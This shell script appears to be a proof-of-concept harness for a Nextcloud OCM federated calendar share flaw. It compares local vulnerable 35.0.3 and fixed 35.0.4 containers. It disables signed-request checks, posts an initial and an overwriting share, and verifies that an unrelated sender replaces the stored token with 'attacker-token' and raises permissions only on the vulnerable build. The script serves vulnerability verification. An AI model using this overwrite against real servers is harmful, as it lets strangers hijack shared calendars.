#!/bin/sh
set -eu

COMPOSE_CMD="${COMPOSE_CMD:-docker compose}"
VULN_URL="${VULN_URL:-http://127.0.0.1:18083}"
FIXED_URL="${FIXED_URL:-http://127.0.0.1:18084}"

compose() { $COMPOSE_CMD "$@"; }
occ() { svc=$1; shift; compose exec -T -u www-data "$svc" php occ "$@"; }
db() { compose exec -T "$1" php -r "$2"; }

wait_up() {
  i=0
  while [ "$i" -lt 90 ]; do
    if curl -sS -o /dev/null "$1/status.php" 2>/dev/null; then return 0; fi
    i=$((i+1)); sleep 2
  done
  echo "[-] $1 did not become ready" >&2
  return 1
}

prepare() {
  svc=$1
  occ "$svc" config:system:set trusted_domains 0 --value=localhost
  occ "$svc" config:system:set trusted_domains 1 --value=127.0.0.1
  occ "$svc" config:system:set overwrite.cli.url --value=http://localhost
  occ "$svc" config:app:set core ocm_signed_request_disabled --value=1 --type=boolean
  compose exec -T -e OC_PASS=sharee-secret -u www-data "$svc" \
    php occ user:add --password-from-env sharee1 >/dev/null 2>&1 || true
  # Old failed requests can exhaust the OCM federation rate limit.
  db "$svc" '$db=new PDO("sqlite:/var/www/html/data/nextcloud.db"); $db->exec("delete from oc_ratelimit_entries");'
}

send_share() {
  url=$1; file=$2
  curl -sS --max-time 30 -H 'Content-Type: application/json' \
    --data-binary "@$file" "$url/ocm/shares" -w '\n%{http_code}\n'
}

show_db() {
  svc=$1
  db "$svc" '$db=new PDO("sqlite:/var/www/html/data/nextcloud.db"); $db->setAttribute(PDO::ATTR_DEFAULT_FETCH_MODE,PDO::FETCH_ASSOC); foreach($db->query("select token,permissions from oc_calendars_federated") as $r){echo json_encode($r),"\n";}'
}

wait_up "$VULN_URL"
wait_up "$FIXED_URL"
prepare nc303
prepare nc304

vuln_initial=$(send_share "$VULN_URL" ocm_initial.json)
vuln_update=$(send_share "$VULN_URL" ocm_update.json)
fixed_initial=$(send_share "$FIXED_URL" ocm_initial.json)
fixed_update=$(send_share "$FIXED_URL" ocm_update.json)

vuln_db=$(show_db nc303)
fixed_db=$(show_db nc304)

echo "vulnerable 35.0.3: initial=$(echo "$vuln_initial" | tail -1) update=$(echo "$vuln_update" | tail -1)"
echo "fixed      35.0.4: initial=$(echo "$fixed_initial" | tail -1) update=$(echo "$fixed_update" | tail -1)"
echo "vulnerable db: $vuln_db"
echo "fixed      db: $fixed_db"

echo "$vuln_initial" | tail -1 | grep -qx '201'
echo "$vuln_update"  | tail -1 | grep -qx '201'
echo "$fixed_initial" | tail -1 | grep -qx '201'
echo "$fixed_update" | tail -1 | grep -qx '403'
echo "$vuln_db"  | grep -q '"token":"attacker-token"'
echo "$vuln_db"  | grep -q '"permissions":15'
echo "$fixed_db" | grep -q '"token":"token-one"'
echo "$fixed_db" | grep -q '"permissions":1'
echo "[+] PASS: unrelated OCM sender overwrites token/permissions only on 35.0.3"
